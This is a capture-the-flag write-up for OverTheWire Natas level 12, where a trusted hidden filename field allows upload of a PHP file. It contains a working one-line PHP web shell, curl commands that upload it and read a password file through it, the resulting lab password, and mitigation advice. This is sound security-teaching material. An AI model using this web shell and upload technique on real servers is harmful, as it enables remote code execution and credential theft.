# OverTheWire Natas — Level 12

**Platform:** OverTheWire Natas (free web wargame — no account, no payment)
**Lab type:** Web security / unrestricted file upload (extension from user input)
**Difficulty:** Intermediate
**Solved:** 9 December 2026
**Connection:** `http://natas12.natas.labs.overthewire.org/` (password from Level 11)

## Objective

Find the password for natas13. The page lets you upload a JPEG (max 1 KB).

## Solution

1. Log in as `natas12` (password from Level 11). View the source (`index-source.html`). The upload path is built from the `filename` POST field:
   ```php
   function makeRandomPathFromFilename($dir, $fn) {
       $ext = pathinfo($fn, PATHINFO_EXTENSION);
       return makeRandomPath($dir, $ext);
   }
   if (array_key_exists("filename", $_POST)) {
       $target_path = makeRandomPathFromFilename("upload", $_POST["filename"]);
       // ... size check only, then move_uploaded_file(...)
   }
   ```
   The `filename` field is a hidden form field — fully user-controllable — and its extension decides the saved file's extension. There is no check on the file's content or type.
2. Upload a PHP web shell, setting `filename` to `shell.php`:
   ```
   printf '<?php passthru($_GET["cmd"]); ?>' > /tmp/natas/shell.php
   curl -u natas12:<password> -F "MAX_FILE_SIZE=1000" -F "filename=shell.php" \
        -F "uploadedfile=@/tmp/natas/shell.php" http://natas12.natas.labs.overthewire.org/index.php
   ```
   Response: `The file <a href="upload/2dyxrpguhh.php">upload/2dyxrpguhh.php</a> has been uploaded`
3. Use the shell to read the next password:
   ```
   curl -u natas12:<password> "http://natas12.natas.labs.overthewire.org/upload/2dyxrpguhh.php?cmd=cat%20/etc/natas_webpass/natas13"
   ```
   Output: `g8ba0olAzaSJuyS4gnmbdVVigAICLG1k`

## Result

Password for natas13: `g8ba0olAzaSJuyS4gnmbdVVigAICLG1k` — verified by logging in as natas13 (HTTP 200).

## Practical Explanation

- **The extension came from the attacker:** the server trusted the hidden `filename` field to choose the extension, so a `.php` extension was trivially supplied. The uploaded content was never validated.
- **Upload + execute = remote code execution:** the file lands in a web-accessible `upload/` directory, so requesting it runs the PHP.

## Lessons Learned

- Hidden form fields are user input — never trust them for security decisions.
- When an upload's saved name/extension derives from a request parameter, change the parameter.

## Mitigation

- Validate uploads server-side: check the real content type, generate a random server-side filename, and force a safe extension.
- Store uploads outside the web root (or in a directory with script execution disabled) and serve them through a handler.
